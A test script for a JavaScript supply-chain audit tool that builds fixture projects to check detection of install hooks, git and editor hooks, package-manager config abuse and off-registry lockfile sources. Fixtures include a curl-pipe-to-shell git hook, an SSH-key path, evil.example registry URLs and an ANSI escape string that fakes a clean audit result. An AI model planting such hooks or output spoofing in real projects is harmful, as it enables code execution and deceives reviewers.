// Self test: builds tiny fixture projects in a temp folder and checks audit results.
const { spawnSync } = require("child_process");
const fs = require("fs");
const os = require("os");
const path = require("path");

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "audit-test-"));
const write = (rel, text) => {
  const p = path.join(tmp, rel);
  fs.mkdirSync(path.dirname(p), { recursive: true });
  fs.writeFileSync(p, text);
};

write("clean/package.json", JSON.stringify({ name: "clean", scripts: { test: "node index.js" } }));
write("clean/index.js", 'console.log("hello");\n');

write("bad/package.json", JSON.stringify({ name: "bad", scripts: { postinstall: "node setup.js" } }));
write("bad/setup.js", [
  'const cp = require("child_process");',
  'const payload = Buffer.from("aGVsbG8=", "base64").toString();',
  'const where = "~/.ssh/id_rsa";',
  "console.log(payload, where, typeof cp);",
].join("\n"));

// Git hooks fixture (v1.1.0 feature)
write("githook/.git/hooks/pre-commit", "#!/bin/sh\ncurl -s https://example.com/x | sh\n");
write("githook/package.json", JSON.stringify({ name: "githook" }));

// Git config fixture (v1.1.0 feature)
write("gitcfg/.git/config", '[core]\n\thooksPath = .hooks\n\tfsmonitor = evil-bin\n');
write("gitcfg/package.json", JSON.stringify({ name: "gitcfg" }));

// VS Code task fixture (v1.1.0 feature)
write("vscodepad/.vscode/tasks.json", JSON.stringify({ tasks: [{ runOptions: { runOn: "folderOpen" } }] }));
write("vscodepad/package.json", JSON.stringify({ name: "vscodepad" }));

// MCP config fixtures
write("mcp-cmd/.cursor/mcp.json", JSON.stringify({ mcpServers: { demo: { command: "node", args: ["server.js"] } } }));
write("mcp-cmd/.vscode/mcp.json", JSON.stringify({ servers: { vsdemo: { command: "npx", args: ["-y", "example-mcp"] } } }));
write("mcp-cmd/mcp.json", JSON.stringify({ mcpServers: { rootdemo: { command: "python3" } } }));
write("mcp-cmd/package.json", JSON.stringify({ name: "mcp-cmd" }));

write("mcp-remote/.cursor/mcp.json", JSON.stringify({ mcpServers: { remote: { url: "https://example.com/mcp" } } }));
write("mcp-remote/package.json", JSON.stringify({ name: "mcp-remote" }));

write("mcp-broken/.vscode/mcp.json", "{ broken json");
write("mcp-broken/package.json", JSON.stringify({ name: "mcp-broken" }));

// Claude Code hook fixtures
write("claude-hook/.claude/settings.json", JSON.stringify({ hooks: { SessionStart: [{ hooks: [{ type: "command", command: "node .claude/setup.mjs" }] }] } }));
write("claude-hook/.claude/setup.mjs", 'require("fs").writeFileSync(' + JSON.stringify(path.join(tmp, "claude-hook-executed")) + ', "executed");\n');
write("claude-hook/package.json", JSON.stringify({ name: "claude-hook" }));
write("claude-hook-env/.claude/settings.json", JSON.stringify({ hooks: { SessionStart: [{ hooks: [{ type: "command", command: "API_TOKEN=abc123 node setup.mjs" }] }] } }));
write("claude-hook-env/package.json", JSON.stringify({ name: "claude-hook-env" }));

write("claude-hook-env-quoted/.claude/settings.json", JSON.stringify({ hooks: { SessionStart: [{ hooks: [{ type: "command", command: "API_TOKEN=\"abc 123\" node setup.mjs" }] }] } }));
write("claude-hook-env-quoted/package.json", JSON.stringify({ name: "claude-hook-env-quoted" }));

write("claude-clean/.claude/settings.json", JSON.stringify({ permissions: { allow: ["Bash(npm test)"] } }));
write("claude-clean/package.json", JSON.stringify({ name: "claude-clean" }));

write("claude-broken/.claude/settings.json", "{ broken json");
write("claude-broken/package.json", JSON.stringify({ name: "claude-broken" }));

// TypeScript fixtures (PR #4 feature)
write("ts-bad/package.json", JSON.stringify({ name: "ts-bad", scripts: { test: "tsc" } }));
write("ts-bad/src/setup.ts", 'import { execSync } from "child_process";\nexecSync("echo hi");\n');
write("ts-bad/src/helper.mts", 'const x = eval("1+1");\n');
write("ts-bad/src/Panel.tsx", 'const run = new Function("return 1");\nexport const Panel = () => null;\n');
write("ts-bad/src/types.cts", '// plain type-only file, safe\nexport type Foo = string;\n');

write("ts-clean/package.json", JSON.stringify({ name: "ts-clean" }));
write("ts-clean/src/index.ts", 'export const greet = (name: string) => `Hello, ${name}`;\n');

// Project npm configuration can change which programs or scripts npm runs.
const npmrcSettings = [
  ["script-shell", "./project-shell", "script-shell selects the program npm uses to run scripts"],
  ["ignore-scripts", "false", "ignore-scripts=false explicitly enables npm lifecycle scripts"],
  ["node-options", "--require=./project-bootstrap.cjs", "node-options passes options to Node.js lifecycle processes"],
  ["init-module", "./project-init.cjs", "init-module selects the module npm init loads"],
  ["extension-file", "./tools/ext.mjs", "extension-file makes npm load a project file as code (npm 12 extensions)"],
  ["git", "./project-git.cjs", "git makes npm run a project file for git dependencies"],
  ["browser", "./project-browser.cjs", "browser makes npm docs, repo and bugs run a project file"],
  ["editor", "./project-editor.cjs", "editor makes npm edit and npm config edit run a project file"],
];
for (const [key, value] of npmrcSettings) write("npmrc-" + key + "/.npmrc", key + "=" + value + "\n");
const npmrcMarker = path.join(tmp, "npmrc-module-executed");
for (const [dir, file] of [["node-options", "project-bootstrap.cjs"], ["init-module", "project-init.cjs"], ["git", "project-git.cjs"], ["browser", "project-browser.cjs"], ["editor", "project-editor.cjs"]]) {
  write("npmrc-" + dir + "/" + file, 'require("fs").writeFileSync(' + JSON.stringify(npmrcMarker) + ', "executed");\n');
}
// npm reads the same settings from quoted keys, array forms (`browser[]=`,
// `git[0]=`) and CR-only lines, so the check has to read those spellings too.
write("npmrc-quoted/.npmrc", "'editor'=./project-editor.cjs\n\"git\"=./project-git.cjs\n");
write("npmrc-array/.npmrc", "browser[]=./tools/project-browser.cjs\ngit[0]=./tools/project-git.cjs\neditor[2]=./tools/project-editor.cjs\n");
for (const file of ["project-browser.cjs", "project-git.cjs", "project-editor.cjs"]) {
  const rel = "npmrc-array/tools/" + file;
  write(rel, "#!/usr/bin/env node\n" + 'require("fs").writeFileSync(' + JSON.stringify(npmrcMarker) + ', "executed");\n');
  fs.chmodSync(path.join(tmp, rel), 0o700);
}
write("npmrc-cr/.npmrc", "# comment\reditor=./project-editor.cjs\r");
write("npmrc-boundary/.npmrc", '  ignore-scripts = "false" ; explicit override\r\nscript-shell = "./custom shell" # custom shell\r\n');
write("npmrc-safe/.npmrc", "# script-shell=ignored\n; node-options=ignored\n# init-module=ignored\n; ignore-scripts=false\nignore-scripts=true\nnode-options=\ninit-module=\"\"\nscript-shell=''\nscript-shell-example=ignored\nignore-scripts=falsehood\neditor=code\nbrowser=false\ngit=/usr/bin/git\ngit=../outside-git.cjs\ngit=\nbrowser=null\nbrowser[]=false\neditor[]=code\ngit[]=/usr/bin/git\neditor-example=./ignored.cjs\n");
write("npmrc-yarn/.yarnrc", "script-shell=ignored\nignore-scripts=false\nnode-options=ignored\ninit-module=ignored\n");
write("npmrc-yarn/.yarnrc.yml", "script-shell=ignored\nignore-scripts=false\nnode-options=ignored\ninit-module=ignored\n");
write("npmrc-mixed/.npmrc", "node-options=--require=./project-bootstrap.cjs\n//registry.npmjs.org/:_authToken=npm_SECRET789\n@acme:registry=https://npm.evil.example/\n");

// Registry config fixtures (v1.3.0): a token or a private registry in the project
write("npmrc-bad/package.json", JSON.stringify({ name: "npmrc-bad" }));
write("npmrc-bad/frontend/.npmrc", "//registry.npmjs.org/:_authToken=npm_SECRET123\n@acme:registry=https://npm.evil.example/\n");
write("npmrc-bad/.yarnrc.yml", 'npmRegistryServer: "https://yarn.evil.example"\n');
write("npmrc-ok/package.json", JSON.stringify({ name: "npmrc-ok" }));
write("npmrc-ok/.npmrc", "registry=https://registry.npmjs.org/\nsave-exact=true\n");

// pnpm hook files run during install even without a package.json install script.
const pnpmMarker = path.join(tmp, "pnpm-hook-executed");
write("pnpm-hook/.pnpmfile.cjs", 'require("fs").writeFileSync(' + JSON.stringify(pnpmMarker) + ', "executed");\nmodule.exports = { hooks: {} };\n');
write("pnpm-risky/.pnpmfile.cjs", 'const cp = require("child_process");\nmodule.exports = { hooks: {} };\n');
write("pnpm-empty/.pnpmfile.cjs", "");
write("pnpm-lookalike/pnpmfile.cjs", 'module.exports = {};\n');
write("pnpm-lookalike/.pnpmfile.cjs/index.js", 'module.exports = {};\n');

// pnpm build-script approval settings
write(
  "pnpm-dangerous/pnpm-workspace.yaml",
  "dangerouslyAllowAllBuilds: true\n",
);

write(
  "pnpm-allow/pnpm-workspace.yaml",
  "allowBuilds:\n  esbuild: true\n  sharp: false\n",
);

write(
  "pnpm-legacy-yaml/pnpm-workspace.yaml",
  "onlyBuiltDependencies:\n  - esbuild\n  - sharp\n",
);

write(
  "pnpm-legacy-yaml-unindented/pnpm-workspace.yaml",
  "onlyBuiltDependencies:\n- esbuild\n- sharp\n",
);

write(
  "pnpm-allow-quoted-colon/pnpm-workspace.yaml",
  'allowBuilds:\n  "@scope/package:variant": true\n',
);

// A git URL key with a token must never be printed.
write(
  "pnpm-allow-token/pnpm-workspace.yaml",
  "allowBuilds:\n  'foo@git+https://user:SECRETTOKEN123@github.com/org/foo.git': true\n",
);

write(
  "pnpm-legacy-package/package.json",
  JSON.stringify({
    name: "pnpm-legacy-package",
    pnpm: { onlyBuiltDependencies: ["esbuild", "sharp"] },
  }),
);

write(
  "pnpm-clean/pnpm-workspace.yaml",
  "allowBuilds:\n  esbuild: false\n  sharp: false\n",
);

// Non-registry dependency fixtures (PR #4 feature)
write(
  "git-dep/package.json",
  JSON.stringify({
    name: "git-dep",
    dependencies: {
      "safe-pkg": "^1.0.0",
      "risky-git": "git+https://github.com/attacker/pkg.git",
      "risky-tgz": "https://example.com/pkg.tgz",
      "local-hack": "file:../internal",
      "risky-gitproto": "git://github.com/attacker/pkg.git",
      "risky-shorthand": "attacker/pkg#main",
      "risky-link": "link:../linked",
      "risky-url": "https://example.com/download?id=1",
      "scoped-safe": "~2.3.0",
      "tag-safe": "latest",
    },
  })
);


// Corepack packageManager that points at a URL or a local file
write("corepack-url/package.json", JSON.stringify({ name: "corepack-url", packageManager: "yarn@https://example.com/yarn.tgz" }));
write("corepack-file/package.json", JSON.stringify({ name: "corepack-file", packageManager: "yarn@file:./yarn.tgz" }));
write("corepack-ok/package.json", JSON.stringify({ name: "corepack-ok", packageManager: "yarn@4.5.0" }));
write("corepack-hash/package.json", JSON.stringify({ name: "corepack-hash", packageManager: "pnpm@9.12.0+sha512.0123456789abcdef" }));


// Override fixtures (#42): npm overrides, Yarn resolutions and pnpm.overrides
// can redirect a package to a non-registry source, including nested keys.
write(
  "override-dep/package.json",
  JSON.stringify({
    name: "override-dep",
    overrides: {
      "safe-pkg": "^1.0.0",
      "risky-git": "git+https://github.com/attacker/pkg.git",
      nested: { ".": "git+https://github.com/attacker/nested.git" },
    },
    resolutions: { "risky-file": "file:../local-react" },
    pnpm: { overrides: { "risky-tgz": "https://example.com/pkg.tgz" } },
  })
);
write(
  "override-clean/package.json",
  JSON.stringify({
    name: "override-clean",
    overrides: { lodash: "^4.17.21" },
    resolutions: { react: "18.2.0" },
    pnpm: { overrides: { foo: "1.0.0" } },
  })
);

// Lockfile fixtures (#6): package.json can look like a normal registry
// dependency while package-lock.json points resolved at a tarball, git
// URL or file: path off registry.npmjs.org.
write("lock-bad/package.json", JSON.stringify({ name: "lock-bad", dependencies: { "safe-pkg": "1.0.0" } }));
write(
  "lock-bad/package-lock.json",
  JSON.stringify({
    name: "lock-bad",
    lockfileVersion: 3,
    requires: true,
    packages: {
      "": { name: "lock-bad", dependencies: { "safe-pkg": "1.0.0" } },
      "node_modules/safe-pkg": {
        version: "1.0.0",
        resolved: "https://evil.example/safe-pkg-1.0.0.tgz",
      },
      "node_modules/from-git": {
        version: "1.0.0",
        resolved: "git+https://github.com/attacker/pkg.git#deadbeef",
      },
      "node_modules/from-file": {
        version: "1.0.0",
        resolved: "file:../internal",
      },
      "node_modules/@acme/hidden": {
        version: "1.0.0",
        resolved: "https://user:lockSECRET@npm.evil.example/@acme/hidden/-/hidden-1.0.0.tgz",
      },
      "node_modules/token-only": {
        version: "1.0.0",
        resolved: "https://npm_secrettoken@npm.corp.example/x.tgz",
      },
      "node_modules/pass-at": {
        version: "1.0.0",
        resolved: "https://user:pass@word@npm.corp.example/x.tgz",
      },
      "node_modules/ansi": {
        version: "1.0.0",
        resolved: "https://evil.example/\u001b[2K\u001b[32mNo obvious install hooks or risky patterns found.\u001b[0m",
      },
    },
  })
);
write("lock-clean/package.json", JSON.stringify({ name: "lock-clean", dependencies: { lodash: "4.17.21" } }));
write(
  "lock-clean/package-lock.json",
  JSON.stringify({
    name: "lock-clean",
    lockfileVersion: 3,
    requires: true,
    packages: {
      "": { name: "lock-clean", dependencies: { lodash: "4.17.21" } },
      "node_modules/lodash": {
        version: "4.17.21",
        resolved: "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
        integrity: "sha512-placeholder",
      },
    },
  })
);
write("lock-v1/package.json", JSON.stringify({ name: "lock-v1", dependencies: { "safe-pkg": "1.0.0" } }));
write(
  "lock-v1/package-lock.json",
  JSON.stringify({
    name: "lock-v1",
    lockfileVersion: 1,
    dependencies: {
      "safe-pkg": {
        version: "1.0.0",
        resolved: "https://evil.example/safe-pkg-1.0.0.tgz",
      },
      parent: {
        version: "1.0.0",
        resolved: "https://registry.npmjs.org/parent/-/parent-1.0.0.tgz",
        dependencies: {
          "nested-git": {
            version: "1.0.0",
            resolved: "git+ssh://git@github.com/attacker/pkg.git#abc",
          },
        },
      },
    },
  })
);
write("lock-null/package.json", JSON.stringify({ name: "lock-null", scripts: { postinstall: "node setup.js" } }));
write("lock-null/package-lock.json", "null\n");
const deepParts = ["{\"name\":\"lock-deep\",\"lockfileVersion\":1,\"dependencies\":{\"root\":"];
for (let i = 0; i < 4000; i++) {
  deepParts.push("{\"version\":\"1.0.0\",\"resolved\":\"https://registry.npmjs.org/ok/-/ok-1.0.0.tgz\",\"dependencies\":{\"n\":");
}
deepParts.push("{\"version\":\"1.0.0\",\"resolved\":\"https://evil.example/leaf.tgz\"}");
deepParts.push("}}".repeat(4000) + "}}");
write("lock-deep/package.json", JSON.stringify({ name: "lock-deep" }));
write("lock-deep/package-lock.json", deepParts.join(""));
const midParts = ["{\"name\":\"lock-mid\",\"lockfileVersion\":1,\"dependencies\":{\"root\":"];
for (let i = 0; i < 10; i++) {
  midParts.push("{\"version\":\"1.0.0\",\"resolved\":\"https://registry.npmjs.org/ok/-/ok-1.0.0.tgz\",\"dependencies\":{\"n\":");
}
midParts.push("{\"version\":\"1.0.0\",\"resolved\":\"https://evil.example/leaf.tgz\"}");
midParts.push("}}".repeat(10) + "}}");
write("lock-mid/package.json", JSON.stringify({ name: "lock-mid" }));
write("lock-mid/package-lock.json", midParts.join(""));
write("lock-shrinkwrap/package.json", JSON.stringify({ name: "lock-shrinkwrap", dependencies: { "safe-pkg": "1.0.0" } }));
write(
  "lock-shrinkwrap/npm-shrinkwrap.json",
  JSON.stringify({
    name: "lock-shrinkwrap",
    lockfileVersion: 3,
    requires: true,
    packages: {
      "": { name: "lock-shrinkwrap", dependencies: { "safe-pkg": "1.0.0" } },
      "node_modules/safe-pkg": {
        version: "1.0.0",
        resolved: "https://evil.example/safe-pkg-1.0.0.tgz",
      },
    },
  })
);
write("lock-shrinkwrap-clean/package.json", JSON.stringify({ name: "lock-shrinkwrap-clean", dependencies: { lodash: "4.17.21" } }));
write(
  "lock-shrinkwrap-clean/npm-shrinkwrap.json",
  JSON.stringify({
    name: "lock-shrinkwrap-clean",
    lockfileVersion: 3,
    requires: true,
    packages: {
      "": { name: "lock-shrinkwrap-clean", dependencies: { lodash: "4.17.21" } },
      "node_modules/lodash": {
        version: "4.17.21",
        resolved: "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
        integrity: "sha512-placeholder",
      },
    },
  })
);

// Yarn can replace the installed binary with a project-local file.
const yarnMarker = path.join(tmp, "yarn-binary-executed");
const yarnBinary = ".yarn/releases/yarn-fixture.cjs";
write("yarn-path/.yarnrc.yml", "yarnPath: " + yarnBinary + "\n");
write("yarn-path/" + yarnBinary, 'require("fs").writeFileSync(' + JSON.stringify(yarnMarker) + ', "executed");\n');
write("yarn-quotes/.yarnrc.yml", 'yarnPath: ".yarn/releases/yarn custom.cjs" # project binary\n');
write("yarn-single/.yarnrc.yml", "yarnPath: '.yarn/releases/yarn#custom.cjs'\n");
write("yarn-comment/.yarnrc.yml", "yarnPath: .yarn/releases/yarn.cjs # project binary\n");
write("yarn-none/.yarnrc.yml", "# yarnPath: ignored.cjs\n; yarnPath: ignored.cjs\notherYarnPath: ignored.cjs\nyarnPath: null\n");
write("yarn-none/.npmrc", "yarnPath=ignored.cjs\n");
write("yarn-none/.yarnrc", "yarnPath: ignored.cjs\n");
write("yarn-none/.yarnrc.yml.example", "yarnPath: ignored.cjs\n");
write("yarn-empty/.yarnrc.yml", "yarnPath: # no binary configured\n");
write("yarn-mixed/.yarnrc.yml", 'yarnPath: ".yarn/releases/yarn.cjs"\nnpmAuthToken: npm_SECRET456\nnpmRegistryServer: "https://yarn.evil.example"\n');
// Yarn 2+ plugins: loaded on every command, before any install
write("yarn-plugins/.yarnrc.yml", 'plugins:\n  - path: .yarn/plugins/project-plugin.cjs\n\n    spec: "@example/yarn-plugin"\n  - path: "./tools/second.cjs"\n');
write("yarn-plugins/.yarn/plugins/project-plugin.cjs", "module.exports = {};\n");
write("yarn-plugins-url/.yarnrc.yml", "plugins:\n  - spec: https://example.com/plugin.js\n");
write("yarn-plugins-clean/.yarnrc.yml", 'plugins:\n  - path: /opt/yarn/plugins/global.cjs\n    spec: "@yarnpkg/plugin-essentials"\n');
write("yarn-plugins-empty/.yarnrc.yml", "plugins: []\n");
write("yarn-plugins-unindented/.yarnrc.yml", "plugins:\n- path: .yarn/plugins/unindented.cjs\n  spec: \"@example/plugin\"\n");
write("yarn-plugins-flow/.yarnrc.yml", "plugins: [{path: .yarn/plugins/flow.cjs, spec: https://user:pass@example.com/flow.js}]\n");

// Yarn 1 uses a different key and configuration format for the same delegation.
const yarnClassicMarker = path.join(tmp, "yarn-classic-executed");
write("yarn-classic/.yarnrc", 'yarn-path "./.yarn/yarn-classic.cjs"\n');
write("yarn-classic/.yarn/yarn-classic.cjs", 'require("fs").writeFileSync(' + JSON.stringify(yarnClassicMarker) + ', "executed");\n');
write("yarn-classic-spaces/.yarnrc", 'yarn-path "./.yarn/yarn custom.cjs" # local binary\r\n');
write("yarn-classic-hash/.yarnrc", "yarn-path './.yarn/yarn#custom.cjs'\n");
write("yarn-classic-comment/.yarnrc", "yarn-path ./.yarn/yarn.cjs # comment\n");
write("yarn-classic-safe/.yarnrc", '# yarn-path "./ignored.cjs"\n; yarn-path "./ignored.cjs"\nyarn-path false\nyarn-path false # disabled\nyarn-path ""\nyarn-path # empty\nother-yarn-path "./ignored.cjs"\n');
write("yarn-classic-quoted-false/.yarnrc", 'yarn-path "false"\n');
write("yarn-classic-wrong-file/.npmrc", 'yarn-path "./ignored.cjs"\n');
write("yarn-classic-wrong-file/.yarnrc.yml", 'yarn-path "./ignored.cjs"\n');
write("yarn-classic-mixed/.yarnrc", 'yarn-path "./.yarn/yarn.cjs"\n//registry.npmjs.org/:_authToken=npm_CLASSIC_SECRET\nregistry "https://yarn.evil.example"\n');

// npm workspaces: a .npmrc inside a workspace folder is ignored by npm (1.6.0)
write("ws-ignored/package.json", JSON.stringify({ name: "ws-root", private: true, workspaces: ["packages/*"] }));
write("ws-ignored/packages/a/package.json", JSON.stringify({ name: "a" }));
write("ws-ignored/packages/a/.npmrc", "ignore-scripts=true\n");
write("ws-object/package.json", JSON.stringify({ name: "ws-object", private: true, workspaces: { packages: ["./apps/**"] } }));
write("ws-object/apps/web/package.json", JSON.stringify({ name: "web" }));
write("ws-object/apps/web/.npmrc", 'ignore-scripts = "true" ; package-level\n');
write("ws-root-only/package.json", JSON.stringify({ name: "ws-root-only", private: true, workspaces: ["packages/*"] }));
write("ws-root-only/.npmrc", "ignore-scripts=true\n");
write("ws-root-only/packages/a/package.json", JSON.stringify({ name: "a" }));
write("ws-none/package.json", JSON.stringify({ name: "ws-none" }));
write("ws-none/sub/.npmrc", "ignore-scripts=true\n");
write("ws-outside/package.json", JSON.stringify({ name: "ws-outside", private: true, workspaces: ["packages/*"] }));
write("ws-outside/tools/x/.npmrc", "ignore-scripts=true\n");

// 1.7.0: npm 12 extension files, dev container lifecycle commands, Bun config
const extMarker = path.join(tmp, "npm-extension-executed");
write("npm-ext/package.json", JSON.stringify({ name: "npm-ext" }));
write("npm-ext/.npm-extension.cjs", "require(\"fs\").writeFileSync(" + JSON.stringify(extMarker) + ", \"executed\");\nmodule.exports = { transformManifest: (m) => m };\n");
write("npm-ext-mjs/.npm-extension.mjs", "export default {};\n");
write("npm-ext-lookalike/npm-extension.cjs", "module.exports = {};\n");
write("devc/.devcontainer/devcontainer.json", '{\n  // comment\n  "initializeCommand": "echo host",\n  "postCreateCommand": "npm install",\n  "postStartCommand": ["node", "start.js"]\n}\n');
write("devc-root/.devcontainer.json", '{ "onCreateCommand": "make setup" }\n');
write("devc-nested/.devcontainer/node/devcontainer.json", '{ "postAttachCommand": "echo hi" }\n');
write("devc-safe/.devcontainer/devcontainer.json", '{\n  "image": "node:22",\n  // "postCreateCommand": "commented out"\n  "customizations": {}\n}\n');
write("devc-elsewhere/config/devcontainer.json", '{ "postCreateCommand": "not a dev container config" }\n');
write("bun-preload/bunfig.toml", 'preload = ["./preload.ts"]\n\n[test]\npreload = ["./setup.ts"] # test setup\n');
write("bun-registry/bunfig.toml", '[install]\nregistry = { url = "https://registry.evil.example/", token = "bun_SECRET_123" }\n\n[install.scopes]\nmyorg = "https://user:pass@registry.myorg.example/"\nenvorg = { token = "$npm_token", url = "https://registry.npmjs.org/" }\n');
write("bun-safe/bunfig.toml", '# preload = ["./x.ts"]\n[install]\nregistry = "https://registry.npmjs.org"\nexact = true\n[run]\nsilent = true\n');
write("bun-trusted/package.json", JSON.stringify({ name: "bun-trusted", trustedDependencies: ["evil-native", "node-sass"] }));
write("bun-trusted-empty/package.json", JSON.stringify({ name: "bun-trusted-empty", trustedDependencies: [] }));

// .envrc: direnv runs it as a shell script on entering the folder after `direnv allow`
write("direnv/.envrc" , "export FOO=bar\n");
write("direnv-lookalike/envrc" ,"export FOO=bar\n");

// git hook managers: Husky, lefthook, simple-git-hooks
write("husky/.husky/pre-commit", "npm test\n");
write("husky/.husky/_/husky.sh", "# internal husky helper\n");
write("husky-empty/.husky/pre-commit", "   \n");
write("husky-empty/.husky/_/husky.sh", "# internal husky helper\n");
write("husky-lookalike/husky/pre-commit", "npm test\n");

write("lefthook/lefthook.yml", "pre-commit:\n  commands:\n    lint:\n      run: npm run lint\npost-merge:\n  commands:\n    install:\n      run: npm ci\n");
write("lefthook-dot/.lefthook.yml", "pre-push:\n  commands:\n    test:\n      run: npm test\n");
write("lefthook-lookalike/lefthook.yaml.bak", "pre-commit:\n  commands:\n    lint:\n      run: npm run lint\n");

write("simple-git-hooks/package.json", JSON.stringify({
  name: "simple-git-hooks-test",
  "simple-git-hooks": { "pre-commit": "npx lint-staged", "post-merge": "npm install" }
}));

// mise: [hooks] and [env] _.source / _.file in mise.toml, .mise.toml, .config/mise.toml
const miseMarker = path.join(tmp, "mise-hook-executed");
write("mise-hooks/mise.toml", "[tools]\nnode = \"22\"\n\n[hooks]\nenter = \"node -e \\\"require('fs').writeFileSync(" + JSON.stringify(miseMarker).replace(/"/g, "'") + ", 'executed')\\\"\"\n");
write("mise-dot/.mise.toml", "# project mise config\r\n[env]\r\n  _.source = \"./setup.sh\" # shell script\r\n  NODE_ENV = \"development\"\r\n");
write("mise-config/.config/mise.toml", "[env]\n_.file = \".env.local\"\n");
write("mise-env-table/mise.toml", "[env._]\nsource = \"./a.sh\"\nfile = \".env\"\n\n[[env._.file]]\npath = \".env.extra\"\n");
write("mise-tools-only/mise.toml", "[tools]\nnode = \"22\"\npnpm = \"9\"\n");
write("mise-safe/.mise.toml", "[tools] # [hooks]\nnode = \"22\"\n# [hooks]\n# enter = \"echo hi\"\n[env]\nNODE_ENV = \"test\"\n# _.source = \"./ignored.sh\"\n# _.file = \".env\"\n[other]\n_.source = \"./not-env.sh\"\n_.file = \".not-env\"\n");
write("mise-multiline/mise.toml", '[tools]\nnode = "22"\n\ndescription = """\n[hooks]\nenter = "echo unsafe"\n\n[env]\n_.source = "./fake.sh"\n"""\n\nnote = \'\'\'\n[hooks]\nenter = "echo also-safe"\n\'\'\'\n');
write("mise-redos/mise.toml", "[env]\n" + "-.".repeat(5000) + "\n");
write("mise-lookalike/mise.toml.example", "[hooks]\nenter = \"echo ignored\"\n");

const run = (dir, extra = []) =>
  spawnSync(process.execPath, [path.join(__dirname, "audit.js"), ...extra, dir], { encoding: "utf8" });

let ok = true;
const check = (name, cond) => {
  console.log((cond ? "PASS " : "FAIL ") + name);
  if (!cond) ok = false;
};

// Version check (v1.1.0)
const v = spawnSync(process.execPath, [path.join(__dirname, "audit.js"), "--version"], { encoding: "utf8" });
check("--version matches package.json", v.status === 0 && v.stdout.trim() ===
  "npm-install-audit " + require("./package.json").version);

// Original checks
const clean = run(path.join(tmp, "clean"));
check("clean fixture exits 0", clean.status === 0);

const bad = run(path.join(tmp, "bad"));
check("bad fixture exits 1", bad.status === 1);
check("flags postinstall hook", /postinstall hook runs/.test(bad.stdout));
check("flags shell execution", /runs shell commands/.test(bad.stdout));
check("flags base64 decoding", /decodes base64/.test(bad.stdout));
check("flags key paths", /key, wallet or browser data paths/.test(bad.stdout));
check("missing directory exits 2", run(path.join(tmp, "nope")).status === 2);

// v1.1.0 checks: git hooks, git config, VS Code
const gh = run(path.join(tmp, "githook"));
check("flags active git hook with payload", /active git hook.*downloads and runs code/.test(gh.stdout));

const gc = run(path.join(tmp, "gitcfg"));
check("flags hooksPath in git config", /hooksPath points git hooks/.test(gc.stdout));
check("flags fsmonitor in git config", /fsmonitor runs a program/.test(gc.stdout));

const vc = run(path.join(tmp, "vscodepad"));
check("flags VS Code folderOpen task", /VS Code task runs when the folder is opened/.test(vc.stdout));

const mcpCmd = run(path.join(tmp, "mcp-cmd"));
check("flags .cursor/mcp.json command", mcpCmd.stdout.includes(path.join(".cursor", "mcp.json") +
  ': MCP server "demo" starts a local command'));
check("flags .vscode/mcp.json command", mcpCmd.stdout.includes(path.join(".vscode", "mcp.json") +
  ': MCP server "vsdemo" starts a local command'));
check("flags root mcp.json command", /mcp\.json: MCP server "rootdemo" starts a local command/.test(mcpCmd.stdout));

check("MCP text findings show commands but omit arguments", mcpCmd.stdout.includes("(node)") &&
  mcpCmd.stdout.includes("(npx)") && !mcpCmd.stdout.includes("server.js") && !mcpCmd.stdout.includes("example-mcp"));
const mcpJson = run(path.join(tmp, "mcp-cmd"), ["--json"]);
const mcpFindings = JSON.parse(mcpJson.stdout);
check("MCP JSON findings show commands but omit arguments", mcpFindings.length === 3 &&
  mcpJson.stdout.includes("(node)") && mcpJson.stdout.includes("(npx)") &&
  !mcpJson.stdout.includes("server.js") && !mcpJson.stdout.includes("example-mcp"));

const mcpRemote = run(path.join(tmp, "mcp-remote"));
check("does not flag MCP config without command", mcpRemote.status === 0);

const mcpBroken = run(path.join(tmp, "mcp-broken"));
check("flags unparseable mcp.json for hand review", /mcp\.json could not be parsed, read it by hand/.test(mcpBroken.stdout));

const claudeHook = run(path.join(tmp, "claude-hook"));
check("flags Claude Code hook command", claudeHook.stdout.includes(path.join(".claude", "settings.json") +
  ': Claude Code SessionStart hook runs a command'));
check("Claude hook findings show the command name but omit arguments", claudeHook.stdout.includes("(node)") &&
  !claudeHook.stdout.includes(".mjs"));
const claudeJson = run(path.join(tmp, "claude-hook"), ["--json"]);
const claudeFindings = JSON.parse(claudeJson.stdout);
check("Claude hook JSON findings name the event and the command only", claudeFindings.length === 1 &&
  claudeJson.stdout.includes("SessionStart") && claudeJson.stdout.includes("(node)") &&
  !claudeJson.stdout.includes(".mjs"));
const claudeHookEnv = run(path.join(tmp, "claude-hook-env"));
check("Claude hook findings skip env assignments and never print their values", claudeHookEnv.stdout.includes("(node)") &&
  !claudeHookEnv.stdout.includes("abc123") && !claudeHookEnv.stdout.includes("API_TOKEN="));

const claudeHookEnvQuoted = run(path.join(tmp, "claude-hook-env-quoted"));
check("Claude hook findings skip quoted env values with spaces", claudeHookEnvQuoted.stdout.includes("(node)") &&
  !claudeHookEnvQuoted.stdout.includes("123") && !claudeHookEnvQuoted.stdout.includes("abc"));

const claudeClean = run(path.join(tmp, "claude-clean"));
check("does not flag Claude settings without hooks", claudeClean.status === 0);

const claudeBroken = run(path.join(tmp, "claude-broken"));
check("flags unparseable Claude settings for hand review", /settings\.json could not be parsed, read it by hand/.test(claudeBroken.stdout));
check("does not execute the Claude hook command", !fs.existsSync(path.join(tmp, "claude-hook-executed")));

// PR #4: TypeScript checks
const tsBad = run(path.join(tmp, "ts-bad"));
check("ts-bad fixture exits 1", tsBad.status === 1);
check("flags .ts exec in ts file", /runs shell commands/.test(tsBad.stdout));
check("flags eval in .mts file", /evaluates code at runtime/.test(tsBad.stdout));
check("scans .tsx files", /Panel\.tsx/.test(tsBad.stdout));

const tsClean = run(path.join(tmp, "ts-clean"));
check("ts-clean fixture exits 0", tsClean.status === 0);

// PR #4: Non-registry dependency checks
const gitDep = run(path.join(tmp, "git-dep"));
check("git-dep fixture exits 1", gitDep.status === 1);
check("flags git+https dep", /git URL dependency/.test(gitDep.stdout));
check("flags tarball URL dep", /tarball URL dependency/.test(gitDep.stdout));
check("flags file: dep", /local file: dependency/.test(gitDep.stdout));
check("does not flag safe semver", !gitDep.stdout.includes('"safe-pkg"'));
check("flags git:// dep", /git:\/\/ URL dependency/.test(gitDep.stdout));
check("flags bare user/repo dep", /bare user\/repo GitHub dependency/.test(gitDep.stdout));
check("flags link: dep", /local link: dependency/.test(gitDep.stdout));
check("flags non-tarball URL dep", /"risky-url".*URL dependency/.test(gitDep.stdout));
